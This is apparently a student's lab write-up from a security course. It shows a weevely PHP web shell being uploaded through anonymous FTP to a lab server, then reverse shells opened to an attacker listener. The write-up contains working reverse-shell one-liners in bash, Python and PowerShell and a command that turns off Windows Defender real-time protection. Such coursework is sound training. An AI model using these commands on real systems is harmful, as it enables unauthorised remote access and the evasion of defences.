## Weevely
First, we will create a new file for the tool [weevely](https://www.kali.org/tools/weevely/) to use that is a copy of our `simple-backdoor.php` file. 

![image](https://github.com/seabar24/SEC-335/assets/71162295/6dc9633f-4bc0-474a-be0f-782e38a9b1d2)

Then I used weevely to generate a password to access the file when uploaded to the ftp server.

![image](https://github.com/seabar24/SEC-335/assets/71162295/a70cb8d5-60c8-4839-af50-10a06f52357d)

```
weevely generate <password> </path/to/file>
```

We will upload this file to the ftp server on the `10.0.5.25` server using the `anonymous` user. The file will be put in the `upload` directory using the `put` command.

Now that the backdoor is uploaded, we will use the following command to access the web server using weevely:
```
weevely http://10.0.5.25/upload/<file> <password>
```

![image](https://github.com/seabar24/SEC-335/assets/71162295/7b93328a-c26c-44dc-8c35-fcb24063db13)

As you can see we now have access to the web server using the tool weevely!

## Reverse Shells

For this reverse shell, we will be using [netcat](https://www.kali.org/tools/netcat/) to run reverse shells in our kali linux environment.

First, we need to start the netcat to listen on port `4449` for the reverse shell. The following command will do this:
```
nc -nlvp 4449
```

For testing this reverse shell, we can login to a rocky box (10.0.17.200) using our `cyber.local` credentials and run a command that will get picked up by the listening port:
```
/bin/bash -i >& /dev/tcp/<ipaddr>/4449 0>&1
```
- <ipaddr> being the IP Address of your kali box

![image](https://github.com/seabar24/SEC-335/assets/71162295/988168ea-12df-4ab7-b48c-8c01695c26d2)

Then using `weevely` from before, we can run a reverse shell on the web server thanks to the backdoor

![image](https://github.com/seabar24/SEC-335/assets/71162295/498133d7-9f78-43f8-9616-a61508dea401)

### Windows Reverse Shell

We can also run a reverse shell within Windows, though before we can run the command to setup the reverse shell, we must disable Windows Defender.

This is because Windows Defender will pick up the reverse shell being ran and not allow it. Run the following command to disable Windows Defender:
```
Set-MpPreference -DisableRealtimeMonitoring $true
```

Once Windows Defender is down, we can run the Windows equivalent to a /bin/bash reverse shell:
```
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKERIP',ATTACKERPORT); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

Make sure that your kali box is listening on port 4449 and you should have a reverse shell to Windows!

![image](https://github.com/seabar24/SEC-335/assets/71162295/6922e2d3-ee47-42eb-b7da-3ed11dc793c9)

### Python Reverse Shell

Using the following python3 command, we can run a python reverse shell for any linux box:
```
python3 -c “import sys, socket, os, pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((‘ipaddr’,4449));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn(‘/bin/bash’);”
```
- Swapping out 'ipaddr' with your linux box of choice

![image](https://github.com/seabar24/SEC-335/assets/71162295/1b4be1c7-fda2-4c43-9e04-f6a223291bd3)

## Reflection

Overall the guided labs were nice and straightforward with a little bit of research here and there. It's building off of last week with the ftp server vulnerability and setting up web shells for use to access the very vulnerable server. Nowadays, I feel it will be more complicated due to the higher demand of cyber security for hackers to easily access and run web shells such as this, at least using the ftp server exploit.